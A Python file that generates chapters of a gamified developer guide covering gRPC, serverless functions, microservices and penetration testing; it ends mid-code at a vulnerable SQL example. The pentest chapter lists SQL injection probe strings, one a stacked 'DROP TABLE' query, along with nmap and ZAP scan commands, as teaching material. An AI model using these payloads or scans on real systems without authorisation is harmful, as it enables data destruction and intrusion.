"""
Chapter content for THE DEVELOPER SYSTEM reference guide.
Chapters 31-40: Arc 6 (Kaiju Defense) continued + start of Arc 7 (Shadow Throne).
"""

from dev_system_pdf import (
    h1, h2, h3, h4, body, body_tight, spacer, code, callout, data_table,
    references, bullet_list, chapter_header, cond_page_break, PageBreak,
    STYLE_BODY, STYLE_BODY_TIGHT,
)


def chapter_31_grpc():
    """31. gRPC & Protocol Buffers"""
    return [
        *chapter_header(31, 'gRPC &amp; Protocol Buffers',
                        'Arc 6: Kaiju Defense', 'Rank: SSS → SSS+  ·  +200 XP',
                        'High-Performance RPC'),

        callout('system',
            '"REST speaks the language of documents. gRPC speaks the language of programs — '
            'binary, typed, fast. When microseconds matter, when services talk to services, '
            'gRPC is the weapon of choice." — The Developer System')[0],
        spacer(10),

        h2('1. The Fast Lane — gRPC Unveiled'),
        body('<b>gRPC</b> is a high-performance RPC (Remote Procedure Call) framework created '
             'by Google and open-sourced in 2015. It uses <b>HTTP/2</b> for transport (multiplexing, '
             'binary framing, header compression) and <b>Protocol Buffers</b> (protobuf) for '
             'serialization. gRPC is dramatically faster than REST+JSON — typically 5-10x in '
             'throughput and lower latency — making it ideal for service-to-service communication '
             'in microservice architectures.'),
        body('gRPC generates client and server stubs from a service definition (the .proto file), '
             'so both sides have type-safe code matching the contract. This eliminates entire '
             'classes of bugs (typos in endpoint names, wrong parameter types, missing fields) '
             'that plague REST+JSON. gRPC is used by Google, Netflix, Dropbox, Square, Cisco, '
             'and many others for internal microservice communication.'),

        h2('2. Protocol Buffers — The Serialization Format'),
        body('<b>Protocol Buffers</b> (protobuf) are Google\'s language-neutral, platform-neutral, '
             'extensible mechanism for serializing structured data — like JSON, but smaller, '
             'faster, and strongly typed. Protobuf was created by Google in 2001 and open-sourced '
             'in 2008. The latest version is <b>proto3</b> (2016), which simplified the language '
             'and removed some proto2 features.'),
        *code('''// hunter.proto — define data structures and services
syntax = "proto3";

package hunter.v1;

// Message types — what your data looks like
message Hunter {
  int32 id = 1;
  string name = 2;
  int32 level = 3;
  string rank = 4;
  repeated string skills = 5;       // repeated = array
  optional string guild = 6;        // optional field
}

message GetHunterRequest {
  int32 id = 1;
}

message ListHuntersRequest {
  optional string rank_filter = 1;
  int32 page_size = 2;
  string page_token = 3;
}

message ListHuntersResponse {
  repeated Hunter hunters = 1;
  string next_page_token = 2;
}

// Service definition — what your API does
service HunterService {
  rpc GetHunter(GetHunterRequest) returns (Hunter);
  rpc ListHunters(ListHuntersRequest) returns (ListHuntersResponse);
  rpc CreateHunter(CreateHunterRequest) returns (Hunter);
  rpc StreamHunters(StreamHuntersRequest) returns (stream Hunter);
}''', 'protobuf'),
        body('Each field in a protobuf message has a number (1, 2, 3...) — these numbers identify '
             'the field in the binary encoding, not the field name. Once a field number is in '
             'use, it can never be reused (would break backward compatibility). Rules: never '
             'change field numbers, never reuse field numbers, reserve removed field numbers '
             'with <code>reserved 7;</code>.'),
        *code('''# Generate code from .proto files (multiple languages)
# Install protoc compiler
brew install protobuf         # macOS
apt install protobuf-compiler # Ubuntu

# Install language-specific plugins
npm install -g protoc-gen-js protoc-gen-grpc-web  # JavaScript/Web
pip install grpcio-tools                            # Python
go install google.golang.org/protobuf/cmd/protoc-gen-go@latest
go install google.golang.org/grpc/cmd/protoc-gen-go-grpc@latest

# Generate code
protoc --go_out=. --go-grpc_out=. hunter.proto     # Go
protoc --python_out=. --grpc_python_out=. hunter.proto  # Python
protoc --js_out=. --grpc-web_out=. hunter.proto     # JS + gRPC-Web''', 'bash'),

        h2('3. gRPC Communication Patterns'),
        *data_table(
            ['Pattern', 'Description', 'Use Case'],
            [
                ['Unary', 'Single request, single response (like REST)', 'Simple queries, mutations'],
                ['Server streaming', 'Single request, stream of responses', 'Large result sets, live logs'],
                ['Client streaming', 'Stream of requests, single response', 'Bulk upload, file upload'],
                ['Bidirectional streaming', 'Both sides stream', 'Chat, real-time collaboration'],
            ],
            col_ratios=[0.25, 0.40, 0.35],
        ),
        *code('''// Server implementation (Node.js, using @grpc/grpc-js)
import * as grpc from "@grpc/grpc-js";

const server = new grpc.Server();

server.addService(hunterProto.HunterService.service, {
  // Unary
  getHunter: (call, callback) => {
    const hunter = db.findHunter(call.request.id);
    callback(null, hunter);
  },

  // Server streaming
  streamHunters: (call) => {
    db.findAllHunters().forEach(hunter => {
      call.write(hunter);   // stream each hunter
    });
    call.end();             // signal end of stream
  },

  // Client streaming
  uploadHunters: (call, callback) => {
    const hunters = [];
    call.on("data", (hunter) => hunters.push(hunter));
    call.on("end", () => {
      db.insertMany(hunters);
      callback(null, { count: hunters.length });
    });
  },

  // Bidirectional streaming
  chat: (call) => {
    call.on("data", (message) => {
      // Process incoming message, send response
      call.write({ text: `Echo: ${message.text}` });
    });
    call.on("end", () => call.end());
  }
});

server.bindAsync("0.0.0.0:50051", grpc.ServerCredentials.createInsecure(), (err) => {
  console.log("gRPC server on :50051");
});''', 'javascript'),

        h2('4. gRPC vs REST'),
        *data_table(
            ['Aspect', 'REST + JSON', 'gRPC + Protobuf'],
            [
                ['Performance', 'Slower (text parsing)', '5-10x faster (binary)'],
                ['Payload size', 'Larger (JSON text)', 'Smaller (binary, field numbers)'],
                ['Schema', 'Optional (OpenAPI)', 'Required (.proto)'],
                ['Code generation', 'Optional', 'Built-in'],
                ['Streaming', 'No (HTTP/1.1)', 'Yes (HTTP/2 multiplexing)'],
                ['Browser support', 'Native', 'Requires gRPC-Web proxy'],
                ['Human-readable', 'Yes', 'No (binary)'],
                ['Tooling maturity', 'Excellent', 'Good but less universal'],
            ],
            col_ratios=[0.20, 0.40, 0.40],
        ),

        h2('5. gRPC-Web — Browser Support'),
        body('Browsers don\'t natively support HTTP/2 trailers (which gRPC requires). <b>gRPC-Web</b> '
             'is a proxy that translates between gRPC (server-side) and a browser-friendly format. '
             'A proxy (Envoy, special gRPC-Web proxy) sits between browser and gRPC server, '
             'translating the protocols. This is the standard way to call gRPC services from '
             'browser apps.'),
        *code('''// gRPC-Web client (browser)
import { HunterPromiseClient } from "./hunter_grpc_web_pb";

const client = new HunterPromiseClient("http://localhost:8080");

// Unary call
const response = await client.getHunter({ id: 1 });
console.log(response.getName());         // "Sung Jin-Woo"

// Server streaming
const stream = client.streamHunters({});
stream.on("data", (hunter) => {
  console.log("Got hunter:", hunter.getName());
});
stream.on("end", () => console.log("Stream complete"));''', 'javascript'),

        h2('6. Your Quest: Build a gRPC Service'),
        callout('boss', 'Build a gRPC service: (1) define a .proto file with at least 3 message '
                'types and 1 service with unary + streaming methods; (2) generate stubs for '
                'server (Go/Node/Python) and client; (3) implement the server; (4) write a '
                'client that calls all methods; (5) set up gRPC-Web for browser access.')[0],
        callout('quest', '<b>QUEST COMPLETE: gRPC Mastery</b><br/>'
                '+200 Developer XP  ·  Skill Unlocked: High-Performance RPC  ·  '
                'Rank: SSS → SSS+  ·  New Title: "RPC Master"<br/>'
                'Your services now speak fast. The next Gate awaits: Serverless Architecture.')[0],

        *references([
            ('gRPC Official Documentation', 'https://grpc.io/docs/'),
            ('Protocol Buffers Documentation', 'https://protobuf.dev/'),
            ('gRPC-Web', 'https://github.com/grpc/grpc-web'),
            ('Buf (modern protobuf tooling)', 'https://buf.build/'),
            ('Awesome gRPC', 'https://github.com/grpc-ecosystem/awesome-grpc'),
            ('gRPC vs REST Comparison', 'https://cloud.google.com/blog/products/api-management/understanding-grpc-openapi-and-rest-and-when-you-should-use-them'),
        ]),
        PageBreak(),
    ]


def chapter_32_serverless():
    """32. Serverless Architecture"""
    return [
        *chapter_header(32, 'Serverless Architecture',
                        'Arc 6: Kaiju Defense', 'Rank: SSS → SSS+  ·  +200 XP',
                        'Function-as-a-Service'),

        callout('system',
            '"Serverless is not about no servers — it\'s about not thinking about servers. The '
            'cloud provider handles them; you write functions. Pay per execution. Scale to zero. '
            'The ultimate flexibility." — The Developer System')[0],
        spacer(10),

        h2('1. The Invisible Army — Serverless Unveiled'),
        body('<b>Serverless</b> is a cloud computing model where the cloud provider dynamically '
             'manages the allocation and provisioning of servers. Developers write functions '
             '(FaaS — Function as a Service) that execute in response to events; the provider '
             'handles scaling, OS maintenance, security patches, and capacity planning. You pay '
             'only for actual execution time, measured in milliseconds.'),
        body('The first major FaaS was AWS Lambda, launched in 2014. Today, every major cloud '
             'has a FaaS offering: AWS Lambda, Google Cloud Functions, Azure Functions, '
             'Cloudflare Workers, Vercel Functions, Netlify Functions. Serverless is excellent '
             'for sporadic workloads, event-driven processing, and startups that want to '
             'minimize operational overhead. It\'s less suitable for long-running processes, '
             'predictable high-traffic workloads (where reserved capacity is cheaper), or '
             'latency-sensitive applications (cold starts).'),

        h2('2. When to Use Serverless'),
        *data_table(
            ['Good Fit', 'Bad Fit'],
            [
                ['Sporadic / unpredictable traffic', 'Steady high traffic (reserved capacity cheaper)'],
                ['Event-driven (webhooks, file uploads, cron)', 'Long-running tasks (>15 min)'],
                ['Prototypes, MVPs', 'Latency-sensitive (cold starts)'],
                ['Microservices with low call volume', 'Stateful applications'],
                ['Batch processing (image resize, ETL)', 'Real-time / streaming'],
                ['Multi-cloud portability (Cloudflare Workers)', 'Heavy compute (HPC, ML training)'],
            ],
            col_ratios=[0.50, 0.50],
        ),

        h2('3. AWS Lambda — The Original FaaS'),
        *code('''// AWS Lambda function (Node.js)
export const handler = async (event, context) => {
  // event: API Gateway event, S3 event, SQS event, etc.
  // context: runtime info (function name, deadline, etc.)

  console.log("Event:", JSON.stringify(event, null, 2));

  const httpMethod = event.httpMethod || event.requestContext?.http?.method;
  const path = event.path || event.requestContext?.http?.path;

  if (httpMethod === "GET" && path === "/hunters") {
    const hunters = await getAllHunters();
    return {
      statusCode: 200,
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(hunters)
    };
  }

  if (httpMethod === "POST" && path === "/hunters") {
    const body = JSON.parse(event.body);
    const newHunter = await createHunter(body);
    return {
      statusCode: 201,
      body: JSON.stringify(newHunter)
    };
  }

  return { statusCode: 404, body: JSON.stringify({ error: "Not found" }) };
};''', 'javascript'),
        *code('''# Deploy with AWS SAM (Serverless Application Model)
# template.yaml
Resources:
  HunterFunction:
    Type: AWS::Serverless::Function
    Properties:
      CodeUri: ./
      Handler: index.handler
      Runtime: nodejs20.x
      MemorySize: 256
      Timeout: 30
      Events:
        GetHunters:
          Type: Api
          Properties:
            Path: /hunters
            Method: GET
        CreateHunter:
          Type: Api
          Properties:
            Path: /hunters
            Method: POST
      Environment:
        Variables:
          DATABASE_URL: !Ref DatabaseUrl

# Build and deploy
sam build
sam deploy --guided''', 'yaml'),

        h2('4. Cloudflare Workers — Edge Serverless'),
        body('Cloudflare Workers are different from traditional FaaS — they run on Cloudflare\'s '
             'edge network (300+ locations worldwide), use V8 isolates (not containers), and '
             'start in <5ms (no cold start problem). Workers are excellent for edge logic: '
             'A/B testing, geolocation routing, auth gates, image transformation, edge caching.'),
        *code('''// Cloudflare Worker — runs at the edge
export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);

    // Edge-side A/B testing
    const variant = Math.random() < 0.5 ? "A" : "B";
    const destination = variant === "A"
      ? "https://variant-a.example.com"
      : "https://variant-b.example.com";

    const response = await fetch(destination + url.pathname, request);

    // Add cookie to track variant
    response.headers.set("Set-Cookie", `variant=${variant}; Path=/`);

    return response;
  },

  // Scheduled Worker (cron trigger)
  async scheduled(event, env, ctx) {
    ctx.waitUntil(purgeStaleCache(env));
  }
};''', 'javascript'),

        h2('5. Vercel / Netlify Functions — For Frontend Developers'),
        body('Vercel and Netlify provide serverless functions optimized for frontend developers. '
             'Each function is a file in your repo (e.g., <code>api/hunters.ts</code>), '
             'auto-deployed with the rest of your site. Excellent for small APIs, webhooks, '
             'and SSR endpoints.'),
        *code('''// Vercel Serverless Function — api/hunters.ts
import { NextRequest, NextResponse } from "next/server";

export async function GET(request: NextRequest) {
  const hunters = await db.hunter.findMany();
  return NextResponse.json(hunters);
}

export async function POST(request: NextRequest) {
  const body = await request.json();
  const newHunter = await db.hunter.create({ data: body });
  return NextResponse.json(newHunter, { status: 201 });
}

// Vercel auto-deploys this file to /api/hunters
// No server config, no Docker, no infrastructure''', 'typescript'),

        h2('6. Cold Starts'),
        body('A <b>cold start</b> is the latency penalty when a serverless function is invoked '
             'after being idle. The provider must provision a container, load your code, and '
             'initialize the runtime before the function executes. Cold starts typically add '
             '500ms-3s to the first request after idle. Subsequent requests within ~15 minutes '
             'are warm (no penalty).'),
        *data_table(
            ['Strategy', 'How It Helps'],
            [
                ['Reduce dependencies', 'Smaller bundle = faster cold start'],
                ['Use lighter runtimes', 'Node.js/Python faster than Java/C#'],
                ['Provisioned concurrency (AWS)', 'Pre-warm N instances (paid feature)'],
                ['Schedule keep-alive pings', 'Cron every 5 min to prevent idle'],
                ['Use Cloudflare Workers', 'V8 isolates start in <5ms (no cold start)'],
            ],
            col_ratios=[0.40, 0.60],
        ),

        h2('7. The Serverless Cost Model'),
        body('Serverless pricing is per-invocation + per-GB-second of execution. For sporadic '
             'workloads, this is dramatically cheaper than running a server 24/7. For steady '
             'high-traffic workloads, serverless can be MORE expensive than reserved capacity.'),
        *code('''# AWS Lambda pricing (us-east-1, 2024)
# Free tier: 1M requests/month + 400,000 GB-seconds free
# After free tier:
#   $0.20 per 1M requests
#   $0.0000166667 per GB-second

# Example: 1M requests/month, 256MB, 100ms each
# GB-seconds: 1M * 0.25GB * 0.1s = 25,000 GB-s
# Cost: $0.20 (requests) + $0.42 (compute) = $0.62/month

# vs. a $20/month VPS running 24/7
# Serverless wins for low-volume, sporadic traffic
# VPS wins for steady high-volume traffic''', 'bash'),

        h2('8. Serverless Frameworks'),
        *data_table(
            ['Framework', 'Best For', 'Cloud Support'],
            [
                ['AWS SAM', 'AWS-only apps', 'AWS'],
                ['Serverless Framework', 'Multi-cloud, traditional FaaS', 'AWS, Azure, GCP'],
                ['AWS CDK', 'Infrastructure-as-Code with Lambda', 'AWS'],
                ['SST (Serverless Stack)', 'TypeScript-native, full-stack', 'AWS'],
                ['Vercel/Netlify built-in', 'Frontend developers', 'Their platforms'],
                ['Cloudflare Workers + Wrangler', 'Edge computing', 'Cloudflare'],
            ],
            col_ratios=[0.30, 0.40, 0.30],
        ),

        h2('9. Your Quest: Build a Serverless App'),
        callout('boss', 'Build a serverless app: (1) write 3+ Lambda/Worker functions; '
                '(2) trigger them via HTTP, S3 upload, and cron; (3) use a managed database '
                '(DynamoDB or D1); (4) implement observability (CloudWatch logs, X-Ray traces); '
                '(5) calculate cost at 1M req/month.')[0],
        callout('quest', '<b>QUEST COMPLETE: Serverless Mastery</b><br/>'
                '+200 Developer XP  ·  Skill Unlocked: Function-as-a-Service  ·  '
                'Rank: SSS → SSS+  ·  New Title: "Serverless Master"<br/>'
                'Your functions now scale to zero. The next Gate awaits: Microservices.')[0],

        *references([
            ('AWS Lambda Documentation', 'https://docs.aws.amazon.com/lambda/'),
            ('Cloudflare Workers Docs', 'https://developers.cloudflare.com/workers/'),
            ('Vercel Functions', 'https://vercel.com/docs/functions'),
            ('Serverless Framework', 'https://www.serverless.com/'),
            ('SST (Serverless Stack)', 'https://sst.dev/'),
            ('AWS SAM', 'https://aws.amazon.com/serverless/sam/'),
        ]),
        PageBreak(),
    ]


def chapter_33_microservices():
    """33. Microservices"""
    return [
        *chapter_header(33, 'Microservices',
                        'Arc 6: Kaiju Defense', 'Rank: SSS → SSS+  ·  +250 XP',
                        'Distributed Architecture'),

        callout('system',
            '"A monolith is one giant Kaiju — powerful but vulnerable. Microservices are an '
            'army of specialized soldiers — each small, focused, replaceable. Together they '
            'achieve what no single Kaiju could." — The Developer System')[0],
        spacer(10),

        h2('1. The Many — Microservices Unveiled'),
        body('<b>Microservices</b> are an architectural style where an application is composed '
             'of small, independent services that communicate over a network. Each service is '
             'owned by a small team, deployed independently, and built around a business '
             'capability. The term was coined in 2011 and popularized by Martin Fowler and '
             'James Lewis in 2014.'),
        body('Microservices solve a real problem — they enable large organizations to work in '
             'parallel on a single product without stepping on each other. But they introduce '
             'significant complexity: distributed transactions, network failures, service '
             'discovery, observability across services. The rule of thumb: <b>start with a '
             'monolith, extract microservices only when you feel the pain of the monolith</b>. '
             'Premature microservices are a common, expensive mistake.'),

        h2('2. Microservices vs Monolith'),
        *data_table(
            ['Aspect', 'Monolith', 'Microservices'],
            [
                ['Codebase', 'Single repo, single deployable', 'Multiple repos, multiple deployables'],
                ['Database', 'Shared database', 'Database per service (ideal)'],
                ['Communication', 'In-process function calls', 'Network calls (HTTP, gRPC, events)'],
                ['Deployment', 'Whole app deploys together', 'Services deploy independently'],
                ['Scaling', 'Whole app scales together', 'Scale per service'],
                ['Tech stack', 'One language/framework', 'Each service picks its own'],
                ['Team', 'Single team can build', 'Requires multiple teams (Conway\'s Law)'],
                ['Complexity', 'Lower (no distributed systems issues)', 'Higher (network, consistency)'],
                ['Failure', 'One bug can crash whole app', 'Failures isolated per service'],
                ['Best for', 'MVPs, small teams, simple domains', 'Large teams, complex domains, scale'],
            ],
            col_ratios=[0.18, 0.41, 0.41],
        ),

        h2('3. When to Use Microservices'),
        callout('boss', '<b>Adopt microservices when ALL of these are true:</b><br/>'
                '(1) Your team is large enough that monolithic deploys cause coordination pain.<br/>'
                '(2) Different parts of the app have different scaling needs (e.g., search heavy '
                'vs auth heavy).<br/>'
                '(3) You have operational maturity (CI/CD, monitoring, distributed tracing).<br/>'
                '(4) Your domain has clearly bounded contexts (DDD helps here).<br/><br/>'
                '<b>Do NOT adopt microservices if:</b><br/>'
                '• You\'re a small team (5-10 devs).<br/>'
                '• You don\'t have CI/CD and observability.<br/>'
                '• Your domain is small or simple.<br/>'
                '• You\'re building an MVP (you don\'t know the boundaries yet).')[0],

        h2('4. Service Decomposition'),
        body('The hardest part of microservices is <b>finding the right boundaries</b>. Cut '
             'wrong and you\'ll have chatty services, distributed transactions, and a '
             'distributed monolith (worst of both worlds). <b>Domain-Driven Design (DDD)</b> '
             'provides the methodology: identify <b>Bounded Contexts</b> — areas where a '
             'particular domain model applies — and cut services along those lines.'),
        *data_table(
            ['Bad Boundary', 'Why It\'s Bad', 'Better Boundary'],
            [
                ['By technical layer (UI service, DB service)', 'Violates SRP, creates chatty calls', 'By business capability (orders, users, billing)'],
                ['By data table (User service reads user table)', 'Couples services to data structure', 'By domain concept (User includes profile, prefs, history)'],
                ['By HTTP verb (GET service, POST service)', 'No semantic meaning', 'By entity + operations together'],
                ['By team org chart', 'Org changes break architecture', 'By domain, then align team to it'],
            ],
            col_ratios=[0.32, 0.36, 0.32],
        ),

        h2('5. Service Communication'),
        *data_table(
            ['Pattern', 'Description', 'When to Use'],
            [
                ['Synchronous (HTTP/REST, gRPC)', 'Caller waits for response', 'Need immediate response (UI)'],
                ['Asynchronous (Message queue)', 'Caller posts and moves on', 'Background work, decoupling'],
                ['Event-driven (Pub/Sub)', 'One event, multiple subscribers', 'Broadcasting, fan-out workflows'],
                ['Service mesh (Istio, Linkerd)', 'Sidecar proxy handles communication', 'Large deployments, complex policies'],
            ],
            col_ratios=[0.30, 0.40, 0.30],
        ),

        h2('6. API Gateway'),
        body('An <b>API Gateway</b> sits between clients and your microservices, providing a '
             'single entry point. It handles cross-cutting concerns: authentication, rate '
             'limiting, request routing, response aggregation, TLS termination. Popular '
             'gateways: Kong, Tyk, AWS API Gateway, NGINX, Traefik, Envoy.'),
        *code('''# Client → API Gateway → Microservices
#
# Client makes one request to /api/dashboard
# Gateway fans out to multiple services in parallel:
#   GET /api/users/me        (User service)
#   GET /api/orders/recent   (Order service)
#   GET /api/notifications   (Notification service)
# Gateway aggregates responses and returns to client
#
# Benefits:
# - Single endpoint for clients (no service discovery on client)
# - Cross-cutting concerns in one place (auth, rate limit)
# - Reduce client round-trips
# - Hide internal service structure

# Kong API Gateway config example
curl -X POST http://localhost:8001/services \\
  -d "name=hunter-service" \\
  -d "url=http://hunter-service:3000"

curl -X POST http://localhost:8001/services/hunter-service/routes \\
  -d "paths[]=/api/hunters"''', 'bash'),

        h2('7. Distributed Transactions'),
        body('In a monolith, a database transaction spans multiple tables atomically. In '
             'microservices, a single business operation may touch multiple services, each '
             'with its own database — and you can\'t use a traditional ACID transaction. '
             'Two patterns solve this:'),
        h4('Saga Pattern'),
        body('Break the distributed transaction into a sequence of local transactions, each '
             'emitting an event. If any step fails, compensating transactions roll back the '
             'previous steps. Example: Order Service creates order → Payment Service charges '
             'card → Inventory Service reserves items → Shipping Service schedules delivery. '
             'If Shipping fails, emit compensation events: unreserve items, refund payment, '
             'cancel order.'),
        h4('Two-Phase Commit (2PC)'),
        body('A coordinator asks all participants to prepare, then commits if all agree. Slow, '
             'blocking, and fragile — generally avoided in microservices. Use Saga instead.'),

        h2('8. Service Mesh'),
        body('A <b>service mesh</b> handles service-to-service communication via sidecar '
             'proxies. Each service has a small proxy (Envoy, Linkerd) that handles routing, '
             'TLS, retries, circuit breaking, observability. The application code doesn\'t '
             'know about the mesh. Popular meshes: <b>Istio</b>, <b>Linkerd</b>, <b>Consul '
             'Connect</b>. Service meshes add complexity — only adopt when you have 50+ '
             'services and the operational pain justifies it.'),
        *data_table(
            ['Service Mesh Feature', 'What It Does'],
            [
                ['mTLS', 'Mutual TLS between all services (zero-trust network)'],
                ['Traffic splitting', 'Canary deployments, A/B testing at network layer'],
                ['Circuit breaking', 'Stop calling failing services (prevent cascading failure)'],
                ['Distributed tracing', 'Auto-instrument traces across all services'],
                ['Retries + timeouts', 'Configure per service, no code changes'],
                ['Observability', 'Metrics, logs, traces for all inter-service traffic'],
            ],
            col_ratios=[0.30, 0.70],
        ),

        h2('9. Resilience Patterns'),
        h4('Circuit Breaker'),
        body('Stop calling a failing service to prevent cascading failures. After N failures, '
             '"open" the circuit (fail fast); periodically test if service recovered; if so, '
             '"close" the circuit. Libraries: <code>opossum</code> (Node.js), <code>resilience4j</code> '
             '(Java), <code>Hystrix</code> (legacy Java).'),
        *code('''// Circuit breaker pattern (Node.js, using opossum)
import CircuitBreaker from "opossum";

const options = {
  timeout: 5000,        // fail if call takes >5s
  errorThresholdPercentage: 50,  // open circuit at 50% errors
  resetTimeout: 30000   // try again after 30s
};

const breaker = new CircuitBreaker(callExternalService, options);

breaker.on("open", () => console.log("Circuit opened — failing fast"));
breaker.on("close", () => console.log("Circuit closed — service recovered"));

// Usage — falls back to fallback function when circuit is open
const result = await breaker.fire()
  .catch(() => ({ cached: true, data: getCachedData() }));''', 'javascript'),
        h4('Retry with Exponential Backoff'),
        body('Retry failed calls with increasing delay (e.g., 1s, 2s, 4s, 8s). Add <b>jitter</b> '
             '(random variation) to prevent thundering herd. Stop after max retries.'),
        *code('''async function fetchWithRetry(url, maxRetries = 3) {
  for (let attempt = 0; attempt < maxRetries; attempt++) {
    try {
      const response = await fetch(url);
      if (response.ok) return response;
      if (response.status < 500) throw new Error(`HTTP ${response.status}`);
    } catch (err) {
      if (attempt === maxRetries - 1) throw err;
    }
    // Exponential backoff with jitter
    const baseDelay = Math.pow(2, attempt) * 1000;  // 1s, 2s, 4s
    const jitter = Math.random() * 500;
    await new Promise(r => setTimeout(r, baseDelay + jitter));
  }
}''', 'javascript'),

        h2('10. Your Quest: Design Microservices'),
        callout('boss', 'Design a microservices architecture: (1) identify bounded contexts '
                'using DDD; (2) define service boundaries and APIs; (3) choose communication '
                'patterns (sync vs async); (4) set up an API gateway; (5) implement circuit '
                'breakers and retries; (6) add distributed tracing. Pick from: e-commerce, '
                'ride-sharing, social network, or your own idea.')[0],
        callout('quest', '<b>QUEST COMPLETE: Microservices Mastery</b><br/>'
                '+250 Developer XP  ·  Skill Unlocked: Distributed Architecture  ·  '
                'Rank: SSS → SSS+  ·  New Title: "Distributed Architect"<br/>'
                'Your army is now specialized. The next Gate awaits: Penetration Testing.')[0],

        *references([
            ('Martin Fowler — Microservices', 'https://martinfowler.com/articles/microservices.html'),
            ('Microservices.io (Chris Richardson)', 'https://microservices.io/'),
            ('Domain-Driven Design (Eric Evans)', 'https://www.domainlanguage.com/ddd/'),
            ('Istio Service Mesh', 'https://istio.io/'),
            ('Building Microservices (Sam Newman)', 'https://www.oreilly.com/library/view/building-microservices-2nd/9781492034018/'),
            ('The Twelve-Factor App', 'https://12factor.net/'),
        ]),
        PageBreak(),
    ]


def chapter_34_pentest():
    """34. Penetration Testing"""
    return [
        *chapter_header(34, 'Penetration Testing',
                        'Arc 6: Kaiju Defense', 'Rank: SSS → SSS+  ·  +200 XP',
                        'Offensive Security'),

        callout('system',
            '"To defend against a Kaiju, you must think like a Kaiju. Penetration testing is '
            'the art of attacking your own systems — finding weaknesses before the enemy does. '
            'The best defender is a reformed attacker." — The Developer System')[0],
        spacer(10),

        h2('1. The Offensive — Penetration Testing Unveiled'),
        body('<b>Penetration testing</b> (pentesting, ethical hacking) is the practice of '
             'simulating cyberattacks against your own systems to find vulnerabilities before '
             'malicious actors do. A pentester uses the same tools and techniques as a real '
             'attacker, but with permission and a report at the end instead of stolen data.'),
        body('Pentesting is distinct from <b>vulnerability scanning</b> (automated checks for '
             'known issues) and <b>security auditing</b> (manual code/config review). All three '
             'are part of a mature security program. Pentesting is the most realistic — it '
             'tests the entire defense (technical, procedural, human) by actually trying to '
             'break in. Most compliance frameworks (SOC 2, PCI DSS, ISO 27001) require annual '
             'pentests.'),

        h2('2. OWASP Top 10 — The Vulnerability Bible'),
        body('The <b>OWASP Top 10</b> is a list of the most critical web application security '
             'risks, maintained by the Open Worldwide Application Security Project (OWASP). '
             'The list is updated every 3-4 years based on real-world data. The current '
             'version is OWASP Top 10:2021. Every web developer should know these by name.'),
        *data_table(
            ['ID', 'Risk', 'Description'],
            [
                ['A01', 'Broken Access Control', 'Users can access resources they shouldn\'t (IDOR, missing auth)'],
                ['A02', 'Cryptographic Failures', 'Weak encryption, plaintext storage, weak hashing'],
                ['A03', 'Injection', 'SQL injection, command injection, LDAP injection'],
                ['A04', 'Insecure Design', 'Missing security controls at design time (no threat modeling)'],
                ['A05', 'Security Misconfiguration', 'Default credentials, verbose errors, open S3 buckets'],
                ['A06', 'Vulnerable &amp; Outdated Components', 'Using libraries with known CVEs'],
                ['A07', 'Identification &amp; Authentication Failures', 'Weak passwords, no MFA, session fixation'],
                ['A08', 'Software &amp; Data Integrity Failures', 'Unsigned updates, untrusted CI/CD pipelines'],
                ['A09', 'Security Logging &amp; Monitoring Failures', 'Can\'t detect breaches because logs missing'],
                ['A10', 'Server-Side Request Forgery (SSRF)', 'Server makes requests to attacker-controlled URLs'],
            ],
            col_ratios=[0.07, 0.30, 0.63],
        ),

        h2('3. Pentesting Methodology'),
        body('Pentesting follows a structured methodology to ensure thorough coverage:'),
        *bullet_list([
            '<b>Reconnaissance</b> — Gather information about the target (subdomains, tech stack, employee names, public APIs).',
            '<b>Scanning</b> — Port scan (Nmap), service identification, vulnerability scan (Nessus, OpenVAS).',
            '<b>Vulnerability Assessment</b> — Identify potential weaknesses, rank by severity.',
            '<b>Exploitation</b> — Attempt to actually exploit vulnerabilities (Metasploit, manual).',
            '<b>Post-Exploitation</b> — What can you do after exploiting? (pivot, escalate privileges, exfiltrate).',
            '<b>Reporting</b> — Document findings, impact, reproduction steps, and remediation advice.',
        ]),

        h2('4. Burp Suite — The Web Pentester\'s Swiss Army Knife'),
        body('<b>Burp Suite</b> (by PortSwigger) is the leading web application pentesting tool. '
             'It acts as an intercepting proxy — all browser traffic passes through Burp, where '
             'you can inspect, modify, and replay requests. The free Community edition covers '
             'most manual testing; the Professional edition adds automated scanning.'),
        *code('''# Typical Burp workflow:
# 1. Configure browser to use Burp as HTTP proxy (127.0.0.1:8080)
# 2. Browse the target site, exercising all functionality
# 3. Burp's Proxy tab shows every request — inspect for issues
# 4. Send interesting requests to Repeater for modification/replay
# 5. Use Intruder for automated fuzzing (try many inputs)
# 6. Use Scanner (Pro) for automated vulnerability detection

# Example: testing for SQL injection
# Original request: GET /api/hunters?id=1
# Test variations (in Repeater):
#   /api/hunters?id=1'              (single quote — syntax error?)
#   /api/hunters?id=1 OR 1=1        (boolean-based)
#   /api/hunters?id=1 UNION SELECT  -- (UNION-based)
#   /api/hunters?id=1; DROP TABLE-- (stacked queries)''', 'bash'),

        h2('5. OWASP ZAP — The Open-Source Alternative'),
        body('<b>OWASP ZAP</b> (Zed Attack Proxy) is the leading open-source web app scanner. '
             'Free, scriptable, and integrates well with CI/CD. ZAP is a good choice for '
             'automated security testing in pipelines (baselines scans on every PR).'),
        *code('''# Run ZAP in headless mode for CI/CD integration
docker run -t owasp/zap2docker-stable zap-baseline.py \\
  -t https://example.com \\
  -g gen.conf \\
  -r zap-report.html

# Or via the ZAP CLI for scripted scans
zap-cli quick-scan https://example.com
zap-cli active-scan https://example.com

# Integrate with GitHub Actions
- name: OWASP ZAP Baseline Scan
  uses: zaproxy/action-baseline@v0.13.0
  with:
    target: 'https://example.com' ''', 'bash'),

        h2('6. Nmap — Network Discovery'),
        body('<b>Nmap</b> (Network Mapper) is the standard tool for network discovery and '
             'security auditing. It scans for open ports, identifies services and versions, '
             'detects OS, and has a scripting engine (NSE) for advanced detection.'),
        *code('''# Basic scan — top 1000 ports on a host
nmap example.com

# Scan specific ports
nmap -p 80,443,8080 example.com

# Scan all 65535 ports
nmap -p- example.com

# Service + version detection
nmap -sV example.com

# OS detection (requires root)
sudo nmap -O example.com

# Aggressive scan (everything + scripts)
nmap -A example.com

# Scan a subnet
nmap 192.168.1.0/24

# Output to file
nmap -oN scan-results.txt example.com
nmap -oX scan-results.xml example.com   # XML for tooling''', 'bash'),

        h2('7. Common Vulnerabilities &amp; Fixes'),
        h4('SQL Injection'),
        *code('''// VULNERABLE — string concatenation
app.get("/hunters", (req, res) => {
